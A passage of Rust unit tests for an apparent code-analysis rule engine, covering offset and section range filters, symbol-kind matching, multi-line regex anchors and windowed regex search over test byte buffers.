        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);
    assert!(result.matched);
    assert_eq!(
        result.match_count, 1,
        "Only 'the cat sat' should match word boundary, not 'category list'"
    );
    // Evidence contains the matched string value
    assert!(
        result.evidence[0].value.contains("cat"),
        "Evidence should contain the matched word: {:?}",
        result.evidence[0].value
    );
}

// =============================================================================
// Gap #5: offset_range, section_offset, section_offset_range tests
// =============================================================================

#[test]
fn test_eval_raw_offset_range_filters() {
    let report = create_test_report();
    // Place "MARKER" at two locations in binary data
    let mut data = vec![0u8; 200];
    data[10..16].copy_from_slice(b"MARKER"); // offset 10
    data[150..156].copy_from_slice(b"MARKER"); // offset 150

    let ctx = create_test_context(&report, &data);

    // Search only in range [0, 50) — should find first MARKER only
    let location = ContentLocationParams {
        offset_range: Some((0, Some(50))),
        ..Default::default()
    };
    let result = eval_raw(
        TextPattern {
            substr: Some(&"MARKER".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(result.matched);
    assert_eq!(
        result.match_count, 1,
        "Only MARKER at offset 10 should match"
    );

    // Search only in range [100, 200) — should find second MARKER only
    let location2 = ContentLocationParams {
        offset_range: Some((100, Some(200))),
        ..Default::default()
    };
    let result2 = eval_raw(
        TextPattern {
            substr: Some(&"MARKER".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location2,
        &ctx,
        None,
    );
    assert!(result2.matched);
    assert_eq!(
        result2.match_count, 1,
        "Only MARKER at offset 150 should match"
    );

    // Search in range [50, 100) — should find no MARKER
    let location3 = ContentLocationParams {
        offset_range: Some((50, Some(100))),
        ..Default::default()
    };
    let result3 = eval_raw(
        TextPattern {
            substr: Some(&"MARKER".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location3,
        &ctx,
        None,
    );
    assert!(!result3.matched);
}

#[test]
fn test_eval_raw_offset_range_negative() {
    let report = create_test_report();
    // Place "END" at the very end of the data
    let mut data = vec![0u8; 100];
    data[97..100].copy_from_slice(b"END");

    let ctx = create_test_context(&report, &data);

    // Negative offset_range start: last 10 bytes
    let location = ContentLocationParams {
        offset_range: Some((-10, None)),
        ..Default::default()
    };
    let result = eval_raw(
        TextPattern {
            substr: Some(&"END".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(
        result.matched,
        "Negative offset should search from end of file"
    );

    // Negative offset_range too small to reach "END"
    let location2 = ContentLocationParams {
        offset_range: Some((-2, None)),
        ..Default::default()
    };
    let result2 = eval_raw(
        TextPattern {
            substr: Some(&"END".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location2,
        &ctx,
        None,
    );
    assert!(
        !result2.matched,
        "Last 2 bytes should not contain full 'END'"
    );
}

#[test]
fn test_eval_string_section_offset_with_section_map() {
    use crate::composite_rules::section_map::SectionMap;

    let mut report = create_test_report();
    // String at absolute offset 0x1100 (= .text + 0x100)
    report.strings.push(StringInfo {
        value: ("MAGIC".to_string()).into(),
        offset: Some(0x1100),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    // String at absolute offset 0x2050 (= .data + 0x50)
    report.strings.push(StringInfo {
        value: ("OTHER".to_string()).into(),
        offset: Some(0x2050),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });

    let data = vec![0u8; 0x3000];
    let section_map = SectionMap::from_sections_and_size(
        vec![(".text", 0x1000, 0x2000), (".data", 0x2000, 0x3000)],
        0x3000,
    );

    let mut ctx = create_test_context(&report, &data);
    ctx.section_map = Some(&section_map);

    // section + section_offset_range covering .text[0..0x200) — should match MAGIC
    let substr = "MAGIC".to_string();
    let sec_text = ".text".to_string();
    let sec_data = ".data".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&substr),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: Some(&sec_text),
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: Some((0, Some(0x200))),
        arch_clamp: None,
    };
    let result = eval_text(&params, None, &ctx, None);
    assert!(
        result.matched,
        "MAGIC at .text+0x100 should be in range [0, 0x200)"
    );
    assert_eq!(result.match_count, 1);

    // section .data + range covering [0, 0x100) — should match OTHER at .data+0x50
    let substr2 = "OTHER".to_string();
    let params2 = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&substr2),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: Some(&sec_data),
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: Some((0, Some(0x100))),
        arch_clamp: None,
    };
    let result2 = eval_text(&params2, None, &ctx, None);
    assert!(
        result2.matched,
        "OTHER at .data+0x50 should be in range [0, 0x100)"
    );

    // section .text — should NOT find OTHER (it's in .data)
    let params3 = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&substr2),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: Some(&sec_text),
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: Some((0, Some(0x1000))),
        arch_clamp: None,
    };
    let result3 = eval_text(&params3, None, &ctx, None);
    assert!(
        !result3.matched,
        "OTHER should not be found in .text section"
    );
}

#[test]
fn test_eval_raw_section_offset_range() {
    use crate::composite_rules::section_map::SectionMap;

    let report = create_test_report();
    let mut data = vec![0u8; 0x3000];
    // Place "ALPHA" at .text + 0x100 = absolute 0x1100
    data[0x1100..0x1105].copy_from_slice(b"ALPHA");
    // Place "BETA" at .text + 0x800 = absolute 0x1800
    data[0x1800..0x1804].copy_from_slice(b"BETA");

    let section_map = SectionMap::from_sections_and_size(vec![(".text", 0x1000, 0x2000)], 0x3000);

    let mut ctx = create_test_context(&report, &data);
    ctx.section_map = Some(&section_map);

    // section_offset_range [0, 0x200) in .text — should find ALPHA but not BETA
    let location = ContentLocationParams {
        section: Some(".text".to_string()),
        section_offset_range: Some((0, Some(0x200))),
        ..Default::default()
    };
    let result = eval_raw(
        TextPattern {
            substr: Some(&"ALPHA".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(
        result.matched,
        "ALPHA at section offset 0x100 should be in range [0, 0x200)"
    );

    let result2 = eval_raw(
        TextPattern {
            substr: Some(&"BETA".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(
        !result2.matched,
        "BETA at section offset 0x800 should be outside range [0, 0x200)"
    );

    // section_offset_range [0x700, 0x900) — should find BETA but not ALPHA
    let location2 = ContentLocationParams {
        section: Some(".text".to_string()),
        section_offset_range: Some((0x700, Some(0x900))),
        ..Default::default()
    };
    let result3 = eval_raw(
        TextPattern {
            substr: Some(&"BETA".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location2,
        &ctx,
        None,
    );
    assert!(
        result3.matched,
        "BETA at section offset 0x800 should be in range [0x700, 0x900)"
    );
}

#[test]
fn test_eval_string_offset_range_filters() {
    let mut report = create_test_report();
    // String at offset 100
    report.strings.push(StringInfo {
        value: ("target_string".to_string()).into(),
        offset: Some(100),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    // Same string at offset 5000
    report.strings.push(StringInfo {
        value: ("target_string".to_string()).into(),
        offset: Some(5000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let substr = "target_string".to_string();

    // offset_range [0, 200) — should match only the string at offset 100
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&substr),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: Some((0, Some(200))),
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let result = eval_text(&params, None, &ctx, None);
    assert!(result.matched);
    assert_eq!(
        result.match_count, 1,
        "Only string at offset 100 should match"
    );

    // offset_range [4000, 6000) — should match only the string at offset 5000
    let params2 = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&substr),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: Some((4000, Some(6000))),
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let result2 = eval_text(&params2, None, &ctx, None);
    assert!(result2.matched);
    assert_eq!(
        result2.match_count, 1,
        "Only string at offset 5000 should match"
    );
}

// =============================================================================
// eval_symbol `kind:` filter tests
// =============================================================================

fn report_with_import_export_function() -> AnalysisReport {
    let mut report = create_test_report();
    report.imports.push(Import::new("LoadLibraryA", None));
    report
        .exports
        .push(Export::new("MyExport", Some("0x1234".to_string())));
    report.functions.push(Function {
        name: "internal_func".to_string(),
        offset: None,
        size: None,
        complexity: None,
        calls: vec![],
        control_flow: None,
        register_usage: None,
        constants: vec![],
        signature: None,
        nesting: None,
        call_patterns: None,
    });
    report
}

#[test]
fn kind_import_only_matches_imports() {
    let report = report_with_import_export_function();
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    // Without a kind filter the pattern hits across all three categories.
    let all = eval_symbol_with_kind(
        None,
        Some(&"Library".to_string()),
        None,
        None,
        None,
        None,
        None,
        &ctx,
    );
    assert!(all.matched);
    assert_eq!(all.match_count, 1);

    // kind: import narrows to imports only.
    let imports = eval_symbol_with_kind(
        None,
        Some(&"Library".to_string()),
        None,
        None,
        Some(SymbolKind::Import),
        None,
        None,
        &ctx,
    );
    assert!(imports.matched);
    assert_eq!(imports.match_count, 1);
    assert_eq!(imports.evidence[0].value, "LoadLibraryA");

    // kind: export skips imports entirely — no match.
    let exports = eval_symbol_with_kind(
        None,
        Some(&"Library".to_string()),
        None,
        None,
        Some(SymbolKind::Export),
        None,
        None,
        &ctx,
    );
    assert!(!exports.matched);
}

#[test]
fn kind_function_only_matches_functions() {
    let report = report_with_import_export_function();
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = eval_symbol_with_kind(
        None,
        Some(&"internal".to_string()),
        None,
        None,
        Some(SymbolKind::Function),
        None,
        None,
        &ctx,
    );
    assert!(result.matched);
    assert_eq!(result.evidence[0].value, "internal_func");

    // A function name with kind: import should not match.
    let as_import = eval_symbol_with_kind(
        None,
        Some(&"internal".to_string()),
        None,
        None,
        Some(SymbolKind::Import),
        None,
        None,
        &ctx,
    );
    assert!(!as_import.matched);
}

#[test]
fn kind_forward_matches_forwarded_exports_by_name_or_target() {
    let mut report = create_test_report();
    // Forwarded export: name=GetFileAttributesA → target=KERNEL32.GetFileAttributesA
    report.exports.push(Export::forwarded(
        "GetFileAttributesA",
        "KERNEL32.GetFileAttributesA",
    ));
    // Non-forwarded export with a similar-looking name must NOT be counted.
    report
        .exports
        .push(Export::new("GetLangID", Some("0x1010".to_string())));
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    // Matching by export name.
    let by_name = eval_symbol_with_kind(
        None,
        Some(&"GetFileAttributes".to_string()),
        None,
        None,
        Some(SymbolKind::Forward),
        None,
        None,
        &ctx,
    );
    assert!(by_name.matched);
    assert_eq!(by_name.match_count, 1);

    // Matching by forward target (DLL prefix).
    let by_target = eval_symbol_with_kind(
        None,
        Some(&"KERNEL32".to_string()),
        None,
        None,
        Some(SymbolKind::Forward),
        None,
        None,
        &ctx,
    );
    assert!(by_target.matched);
    assert_eq!(by_target.match_count, 1);
    // Evidence carries the export name; the forward target lives in the
    // location column so rule output stays readable.
    assert_eq!(by_target.evidence[0].value, "GetFileAttributesA");
    assert_eq!(
        by_target.evidence[0].location.as_deref(),
        Some("forward → KERNEL32.GetFileAttributesA")
    );

    // kind: forward must ignore the non-forwarded export even if the pattern matches.
    let miss = eval_symbol_with_kind(
        None,
        Some(&"GetLangID".to_string()),
        None,
        None,
        Some(SymbolKind::Forward),
        None,
        None,
        &ctx,
    );
    assert!(!miss.matched);
}

#[test]
fn kind_none_preserves_legacy_semantics() {
    // No `kind:` means the pattern hits the first category that has it;
    // backwards-compat guard so every rule authored before `kind:` landed keeps
    // firing unchanged.
    let report = report_with_import_export_function();
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = eval_symbol_with_kind(
        None,
        Some(&"MyExport".to_string()),
        None,
        None,
        None,
        None,
        None,
        &ctx,
    );
    assert!(result.matched);
    assert_eq!(result.evidence[0].value, "MyExport");
}

// =============================================================================
// Regex builder multi-line guard.
//
// Both `build_regex` (Unicode/cache path) and `compile_bytes_regex` (ASCII byte
// path) MUST enable multi-line so `^` / `$` anchor at `\n` boundaries in raw-text
// mode. The eval_raw flow uses these directly, and trait authors writing
// `regex: '^namespace '` against source code expect line anchoring — without
// multi-line they get whole-file anchoring instead, which never matches a PHP
// file (PHP starts with `<?php`). These tests guard the builders themselves
// against a future refactor that drops the flag.
// =============================================================================

#[test]
fn build_regex_enables_multi_line_anchors() {
    // Unicode path: cached `build_regex` must compile with multi_line so `^`
    // matches start-of-line, not only start-of-haystack.
    let re = crate::composite_rules::evaluators::build_regex(r"^namespace ", false)
        .expect("build_regex must succeed for a simple pattern");
    assert!(
        re.is_match("<?php\n\nnamespace Foo;\n"),
        "build_regex should produce a multi-line regex so `^` matches per-line in raw text"
    );
    assert!(
        !re.is_match("<?php\nuse Foo;\n"),
        "anchored pattern must still reject input where no line begins with the prefix"
    );
}

#[test]
fn compile_bytes_regex_enables_multi_line_anchors() {
    // ASCII byte path: hot loop in eval_raw. Same guarantee required.
    let re = crate::composite_rules::evaluators::compile_bytes_regex(r"^namespace ", false)
        .expect("compile_bytes_regex must succeed for a simple ASCII pattern");
    assert!(
        re.is_match(b"<?php\n\nnamespace Foo;\n"),
        "compile_bytes_regex should produce a multi-line bytes regex"
    );
    assert!(
        !re.is_match(b"<?php\nuse Foo;\n"),
        "byte-regex line anchor must remain strict for non-matching input"
    );
}

#[test]
fn build_regex_dollar_anchors_per_line() {
    // `$` should match before each `\n` as well as at end of haystack.
    let re = crate::composite_rules::evaluators::build_regex(r";$", false).unwrap();
    let haystack = "use Foo\\Bar;\nuse Baz;\n";
    let count = re.find_iter(haystack).count();
    assert!(
        count >= 2,
        "multi-line `$` should match end of every line, got {count} matches"
    );
}

fn eval_raw_regex_on(
    pattern: &str,
    content: &[u8],
    file_type: FileType,
    trait_idx: Option<usize>,
    offsets: Option<&rustc_hash::FxHashMap<usize, Vec<u32>>>,
) -> ConditionResult {
    let report = create_test_report();
    let mut ctx = EvaluationContext::test_only_new(&report, content, file_type);
    if let Some(idx) = trait_idx {
        ctx.current_trait_idx = Some(idx);
    }
    ctx = ctx.with_raw_atom_offsets(offsets);
    let pattern = pattern.to_string();
    let location = ContentLocationParams::default();
    eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    )
}

/// Bounded `A.{0,N}B` must find the match when the gate hands over the atom
/// offset — no second memmem inside `eval_raw`.
#[test]
fn test_eval_raw_window_finds_bounded_match() {
    let mut content = vec![b'x'; 20_000];
    let hit = content.len() as u32;
    content.extend_from_slice(b"PING----PONG");
    content.extend_from_slice(&[b'y'; 1000]);
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let result = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(result.matched);
}

/// 4 KiB is below the old 16 KiB window floor. Bounded patterns must still
/// window around the gate atom. A decoy `PING` far from `PONG` is a real
/// pattern atom (so windowing is allowed) but must not full-scan.
#[test]
fn test_eval_raw_windows_small_js_haystack() {
    // A decoy of each atom (`PONG` before `PING` cannot match), and hits on
    // both atoms of the match: the test holds whichever one the gate picks.
    let mut content = b"PONGPING".to_vec();
    content.extend_from_slice(&vec![b'x'; 4000]);
    let hit = content.len() as u32;
    content.extend_from_slice(b"PING----PONG");
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit, hit + 8]);
    let hit_result = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(hit_result.matched, "atom at the match must window-hit");

    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0, 4]);
    let miss = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&decoy),
    );
    assert!(
        !miss.matched,
        "decoy PING ~4 KiB from PONG must not full-scan"
    );
}

/// Below `MIN_HAYSTACK_TO_WINDOW`, eval_raw still full-scans. A decoy `PING`
/// at byte 0 would miss if windowed (radius ~128, match at ~200).
#[test]
fn test_eval_raw_tiny_haystack_still_full_scans() {
    let mut content = b"PING".to_vec();
    content.extend_from_slice(&[b'x'; 200]);
    content.extend_from_slice(b"PING----PONG");
    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0]);
    let result = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&decoy),
    );
    assert!(
        result.matched,
        "sub-256 B source must full-scan past a decoy atom"
    );
}

/// 400 B is below the old 1 KiB floor and above 256 B. Bounded patterns
/// must window. A decoy `PING` far from `PONG` must not full-scan.
#[test]
fn test_eval_raw_windows_sub_1kib_haystack() {
    // A decoy of each atom (`PONG` before `PING` cannot match), and hits on
    // both atoms of the match: the test holds whichever one the gate picks.
    let mut content = b"PONGPING".to_vec();
    content.extend_from_slice(&vec![b'x'; 300]);
    let hit = content.len() as u32;
    content.extend_from_slice(b"PING----PONG");
    assert!(content.len() > 256 && content.len() < 1024);
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit, hit + 8]);
    let hit_result = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(hit_result.matched, "atom at the match must window-hit");

    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0, 4]);
    let miss = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&decoy),
    );
    assert!(
        !miss.matched,
        "decoy PING ~300 B from PONG must not full-scan"
    );
}

/// Unbounded `\s*` (token spacing) used to force a full eval_raw scan.
/// A decoy `foo` far from `bar` must not full-scan.
#[test]
fn test_eval_raw_windows_unbounded_whitespace() {
    let mut content = b"foo".to_vec();
    content.extend_from_slice(&vec![b'x'; 20_000]);
    let hit = content.len() as u32;
    content.extend_from_slice(b"foo   bar");
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let hit_result = eval_raw_regex_on(
        r"foo\s*bar",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(hit_result.matched, "atom at foo...bar must window-hit");

    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0]);
    let miss = eval_raw_regex_on(
        r"foo\s*bar",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&decoy),
    );
    assert!(
        !miss.matched,
        "decoy foo 20 KiB from bar must not full-scan"
    );
}

/// `foo.*bar` cannot cross newlines (eval_raw does not set `(?s)`). Window the
/// atom's line. A decoy `foo` on its own line must not full-scan to `bar`.
#[test]
fn test_eval_raw_windows_line_local_dot_star() {
    let mut content = b"foo\n".to_vec();
    content.extend_from_slice(&vec![b'x'; 20_000]);
    content.extend_from_slice(b"\nfoo----bar");
    let hit = memchr::memmem::rfind(&content, b"foo").expect("rule atom") as u32;
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let hit_result = eval_raw_regex_on(
        r"foo.*bar",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(
        hit_result.matched,
        "atom on the foo...bar line must window-hit"
    );

    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0]);
    let miss = eval_raw_regex_on(
        r"foo.*bar",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&decoy),
    );
    assert!(
        !miss.matched,
        "decoy foo on its own line must not full-scan"
    );
}

/// `[^\n]*` is the same line-local case as `.` without `(?s)`.
#[test]
fn test_eval_raw_windows_line_local_not_newline() {
    let mut content = b"foo\n".to_vec();
    content.extend_from_slice(&vec![b'x'; 20_000]);
    content.extend_from_slice(b"\nfoo----bar");
    let hit = memchr::memmem::rfind(&content, b"foo").expect("rule atom") as u32;
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let hit_result = eval_raw_regex_on(
        r"foo[^\n]*bar",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(
        hit_result.matched,
        "atom on the foo[^\\n]*bar line must window-hit"
    );

    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0]);
    let miss = eval_raw_regex_on(
        r"foo[^\n]*bar",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&decoy),
    );
    assert!(
        !miss.matched,
        "decoy foo on its own line must not full-scan"
    );
}

/// `(?s)foo.*bar` *can* cross newlines. Windowing the decoy line would FN;
/// eval_raw must still full-scan.
#[test]
fn test_eval_raw_dotall_star_still_full_scans() {
    let mut content = b"foo\n".to_vec();
    content.extend_from_slice(&vec![b'x'; 20_000]);
    content.extend_from_slice(b"\nbar");
    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0]);
    let result = eval_raw_regex_on(
        r"(?s)foo.*bar",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&decoy),
    );
    assert!(
        result.matched,
        "(?s).* must full-scan from a decoy foo to a later-line bar"
    );
}

/// `[\s\S]{0,n}` can span lines. An unbounded `\w+` in the same pattern must
/// not flip us into line-windowing (node-recursive-file-walk FN).
#[test]
fn test_eval_raw_mixed_s_class_not_line_windowed() {
    const PAT: &str = r"\bfs[\w$]{0,3}\.readdirSync[\s\S]{0,300}\.statSync[\s\S]{0,300}\w+\.push";
    let mut content = b"fs.readdirSync(dir)\n".to_vec();
    content.extend_from_slice(b"  x.statSync(p)\n");
    content.extend_from_slice(b"  files.push(p)\n");
    content.extend_from_slice(&vec![b'x'; 2000]);
    let hit = memchr::memmem::find(&content, b"readdirSync").expect("atom") as u32;
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let result = eval_raw_regex_on(PAT, &content, FileType::JavaScript, Some(0), Some(&offsets));
    assert!(
        result.matched,
        "readdirSync / statSync / push on adjacent lines must still match"
    );
}

/// CSS `font-family\s*:` used to skip windowing (`\s*` unbounded, `(^|})`
/// treated as `\A`). eval_raw prefixes `(?m)`, so `^` line-snaps.
#[test]
fn test_eval_raw_windows_css_unbounded_whitespace() {
    const CSS: &str = r"(?i)(^|})[^@{}]{0,80}\{[^}]{0,160}font-family\s*:";
    // eval_raw prefixes `(?m)`, so `^` line-snaps to the next newline after
    // the radius. A newline just past the ~510-byte window keeps the decoy
    // from swallowing the real rule 20 KiB later.
    let mut content = b"font-family\n".to_vec();
    content.extend_from_slice(&vec![b'x'; 600]);
    content.push(b'\n');
    content.extend_from_slice(&vec![b'x'; 20_000]);
    content.extend_from_slice(b"\n}{font-family:");
    let hit = memchr::memmem::rfind(&content, b"font-family").expect("rule atom") as u32;
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let hit_result =
        eval_raw_regex_on(CSS, &content, FileType::JavaScript, Some(0), Some(&offsets));
    assert!(hit_result.matched, "atom at the CSS rule must window-hit");

    let mut decoy = rustc_hash::FxHashMap::default();
    decoy.insert(0, vec![0]);
    let miss = eval_raw_regex_on(CSS, &content, FileType::JavaScript, Some(0), Some(&decoy));
    assert!(
        !miss.matched,
        "decoy font-family 20 KiB from the rule must not full-scan"
    );
}

/// Line-anchored `^` after 20 KiB of filler: windowing must snap to the line.
#[test]
fn test_eval_raw_window_caret_on_later_line() {
    let mut content = vec![b'x'; 20_000];
    content.extend_from_slice(b"\nnamespace Foo;\n");
    let hit = memchr::memmem::find(&content, b"namespace").expect("atom") as u32;
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let result = eval_raw_regex_on(
        r"^namespace ",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(
        result.matched,
        "^namespace must match at a later line under windowed search"
    );
}

/// `\A` is file-absolute. A mid-file atom must not produce a match just
/// because a window starts at the atom — we full-scan (no window) and still
/// must not match.
#[test]
fn test_eval_raw_absolute_anchor_mid_file_does_not_match() {
    let mut content = vec![b'x'; 20_000];
    content.extend_from_slice(b"foo");
    let hit = 20_000u32;
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![hit]);
    let result = eval_raw_regex_on(
        r"\Afoo",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(!result.matched);
}

/// PE / extracted-string types ignore gate offsets and full-scan. Wrong
/// offsets must not hide a real match.
#[test]
fn test_eval_raw_pe_ignores_atom_offsets() {
    let mut content = vec![b'x'; 20_000];
    content.extend_from_slice(b"PING----PONG");
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![0]); // would miss if windowed
    let result = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::Pe,
        Some(0),
        Some(&offsets),
    );
    assert!(result.matched, "PE path must full-scan, not window");
}

/// Two atom hits: first is a false candidate, second is the match. Complete
/// offset lists from the gate must still find the later match.
#[test]
fn test_eval_raw_window_later_hit_after_false_candidate() {
    let mut content = vec![b'x'; 20_000];
    let first = content.len() as u32;
    content.extend_from_slice(b"PING----xxxx");
    content.extend_from_slice(&[b'y'; 200]);
    let second = content.len() as u32;
    content.extend_from_slice(b"PING----PONG");
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![first, second]);
    let result = eval_raw_regex_on(
        r"PING.{0,120}PONG",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(result.matched);
}

/// Offsets from a different regex on the same trait (the `if:` atom) must not
/// window an `unless:` regex.
#[test]
fn test_eval_raw_foreign_offsets_do_not_window() {
    let mut content = b"window.location.origin\n".to_vec();
    content.extend_from_slice(&vec![b'x'; 20_000]);
    let localhost_at = content.len() as u32;
    content.extend_from_slice(b"http://localhost/api");
    let mut offsets = rustc_hash::FxHashMap::default();
    offsets.insert(0, vec![localhost_at + 7]); // start of "localhost"
    let result = eval_raw_regex_on(
        r"window\.location\.(origin|href)",
        &content,
        FileType::JavaScript,
        Some(0),
        Some(&offsets),
    );
    assert!(
        result.matched,
        "unless regex must full-scan when offsets belong to the if atom"
    );
}

#[test]
fn bind_shape_filters_distinguish_syntax_and_preserve_offsets() {
    use crate::composite_rules::condition::ArgFilter;
    for (shape, expected) in [
        (filefacts::ArgShape::String, true),
        (filefacts::ArgShape::Template, false),
        (filefacts::ArgShape::Identifier, false),
        (filefacts::ArgShape::Call, false),
        (filefacts::ArgShape::Expression, false),
    ] {
        let mut report = create_test_report();
        report.filefacts = Some(crate::types::FilefactsView {
            symbols: vec![filefacts::Symbol::Bind {
                target: "pwd".into(),
                shape,
                offset: 7,
            }],
            ..Default::default()
        });
        let ctx = create_test_context(&report, b"<cfset pwd='example'>");
        let filter = ArgFilter {
            kind: Some("string".into()),
            ..Default::default()
        };
        let exact = "pwd".to_string();
        let result = super::eval_symbol_fact(
            SymbolKind::Bind,
            Some(&exact),
            None,
            None,
            Some(&filter),
            &ctx,
        );
        assert_eq!(result.matched, expected, "{shape:?}");
        if expected {
            assert_eq!(result.evidence[0].location.as_deref(), Some("0x7"));
        }
        assert!(
            super::eval_symbol_fact(SymbolKind::Bind, Some(&exact), None, None, None, &ctx).matched
        );
        assert!(
            !super::eval_symbol_fact(
                SymbolKind::Bind,
                Some(&"other".into()),
                None,
                None,
                Some(&filter),
                &ctx
            )
            .matched
        );
    }
}

#[test]
fn binding_shape_and_identifier_regex_schema_reject_ignored_filters() {
    use crate::composite_rules::condition::Condition;
    for (suffix, expected) in [
        ("kind: bind\narg: {kind: string}", true),
        ("kind: bind\narg: {exact: secret}", false),
        ("kind: bind\narg: {kind: typo}", false),
        ("kind: member\narg: {name_regex: pwd}", false),
        ("kind: bind\narg: {kind: string, index: 0}", false),
        ("kind: bind\narg: {kind: string, name_regex: pwd}", false),
        ("kind: bind\nargs: [{kind: string}]", false),
        (
            "kind: call\narg: {index: 0, name_regex: '^session\\.'}",
            true,
        ),
        ("kind: call\narg: {name_regex: '['}", false),
    ] {
        let condition: Condition =
            crate::yaml::from_str(&format!("type: symbol\nexact: pwd\n{suffix}\n")).unwrap();
        assert_eq!(condition.validate().is_ok(), expected, "{suffix}");
    }
}

/// A case-insensitive Unicode `substr` with a validator finds its hit in a
/// lowercased copy whose byte offsets drift from the file's wherever
/// lowercasing changes a char's length (`İ` is 2 bytes, its lowercase 3). The
/// hit must be mapped back before the context window is cut from the
/// original: the drifted offset split an `İ` and panicked.
#[test]
fn raw_unicode_validator_group_uses_original_offsets() {
    let report = create_test_report();
    let content = format!("{} DÉJÀ 45.33.32.156", "İ".repeat(30));
